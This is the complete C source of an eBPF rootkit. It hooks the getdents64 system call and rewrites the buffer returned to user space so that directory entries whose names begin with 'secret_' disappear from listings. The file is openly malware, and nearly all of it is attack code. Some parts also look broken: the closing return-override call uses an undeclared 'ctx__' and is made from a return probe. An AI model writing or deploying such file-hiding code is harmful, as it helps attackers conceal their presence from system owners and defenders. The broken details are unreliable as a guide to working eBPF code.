// rootkit.bpf.c — eBPF kretprobe on sys_getdents64
// hides directory entries whose name starts with the configured prefix.
// compiled with: clang -O2 -g -target bpf -c rootkit.bpf.c -o rootkit.bpf.o

#include "vmlinux.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include <bpf/bpf_core_read.h>

// prefix to hide — any dirent whose d_name starts with this gets snipped
#define PREFIX "secret_"
#define PREFIX_LEN 7

// max bytes we'll scan per getdents64 return buffer.
// ebpf verifier needs bounded loops, so cap it.
#define MAX_BUF_SIZE 4096
#define MAX_ENTRIES 128

// map to stash the user-space buffer pointer + count between
// the kprobe (entry) and kretprobe (return) of getdents64.
struct call_ctx {
    __u64 dirp;  // user-space pointer to linux_dirent64 buffer
};

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, __u32);   // tid
    __type(value, struct call_ctx);
} ctx_map SEC(".maps");

// scratch buffer in a per-cpu array so we can work with user-space data
// inside bpf without stack limits.
struct {
    __uint(type, BPF_MAP_TYPE_PERCPU_ARRAY);
    __uint(max_entries, 1);
    __type(key, __u32);
    __type(value, __u8[MAX_BUF_SIZE]);
} scratch SEC(".maps");

// ---------------------------------------------------------------
// kprobe on entry: capture the dirp argument (second arg to getdents64)
// long getdents64(unsigned int fd, struct linux_dirent64 *dirp, unsigned int count)
// ---------------------------------------------------------------
SEC("kprobe/sys_getdents64")
int BPF_KPROBE(kprobe_getdents64, unsigned int fd, struct linux_dirent64 *dirp)
{
    __u32 tid = (__u32)bpf_get_current_pid_tgid();
    struct call_ctx ctx = {
        .dirp = (__u64)dirp,
    };
    bpf_map_update_elem(&ctx_map, &tid, &ctx, BPF_ANY);
    return 0;
}

// helper: check if a name starts with PREFIX
static __always_inline int has_prefix(const char *name)
{
    const char prefix[] = PREFIX;
    #pragma unroll
    for (int i = 0; i < PREFIX_LEN; i++) {
        if (name[i] != prefix[i])
            return 0;
    }
    return 1;
}

// ---------------------------------------------------------------
// kretprobe: the kernel has filled the buffer, now we patch it.
// we read the buffer into our scratch space, remove matching entries
// by compacting (shifting later entries over hidden ones), then
// write the modified buffer back.
// ---------------------------------------------------------------
SEC("kretprobe/sys_getdents64")
int BPF_KRETPROBE(kretprobe_getdents64, long ret)
{
    if (ret <= 0)
        return 0;

    __u32 tid = (__u32)bpf_get_current_pid_tgid();
    struct call_ctx *ctx = bpf_map_lookup_elem(&ctx_map, &tid);
    if (!ctx)
        return 0;

    __u64 dirp = ctx->dirp;
    bpf_map_delete_elem(&ctx_map, &tid);

    // clamp to what we can handle
    long buf_len = ret;
    if (buf_len > MAX_BUF_SIZE)
        buf_len = MAX_BUF_SIZE;

    // pull the user-space buffer into our scratch area
    __u32 zero = 0;
    __u8 *buf = bpf_map_lookup_elem(&scratch, &zero);
    if (!buf)
        return 0;

    if (bpf_probe_read_user(buf, buf_len, (void *)dirp) != 0)
        return 0;

    // walk the dirent64 entries and compact out any matching prefix.
    // struct linux_dirent64 layout:
    //   u64  d_ino
    //   s64  d_off
    //   u16  d_reclen
    //   u8   d_type
    //   char d_name[]
    long read_pos = 0;
    long write_pos = 0;
    long removed_bytes = 0;

    #pragma unroll
    for (int i = 0; i < MAX_ENTRIES; i++) {
        if (read_pos >= buf_len)
            break;

        // bounds check for reclen read (offset 16-17 in the struct)
        if (read_pos + 19 > MAX_BUF_SIZE)
            break;

        __u16 reclen = *(__u16 *)(buf + read_pos + 16);
        if (reclen == 0 || read_pos + reclen > buf_len)
            break;

        // d_name starts at offset 19
        char *name = (char *)(buf + read_pos + 19);

        if (has_prefix(name)) {
            // skip this entry — don't copy it to write_pos
            removed_bytes += reclen;
            read_pos += reclen;
            continue;
        }

        // copy (shift) entry down if we've removed anything
        if (write_pos != read_pos && reclen > 0) {
            // manual byte copy — bpf has no memmove
            // bounded to MAX_BUF_SIZE for verifier
            for (__u16 b = 0; b < reclen && b < MAX_BUF_SIZE; b++) {
                if (write_pos + b < MAX_BUF_SIZE && read_pos + b < MAX_BUF_SIZE)
                    buf[write_pos + b] = buf[read_pos + b];
            }
        }

        write_pos += reclen;
        read_pos += reclen;
    }

    // if we hid anything, write the compacted buffer back
    if (removed_bytes > 0) {
        long new_len = buf_len - removed_bytes;
        if (new_len > 0 && new_len <= MAX_BUF_SIZE) {
            bpf_probe_write_user((void *)dirp, buf, new_len);

            // override the return value so userspace sees fewer bytes
            bpf_override_return(ctx__, new_len);
        }
    }

    return 0;
}

char LICENSE[] SEC("license") = "GPL";
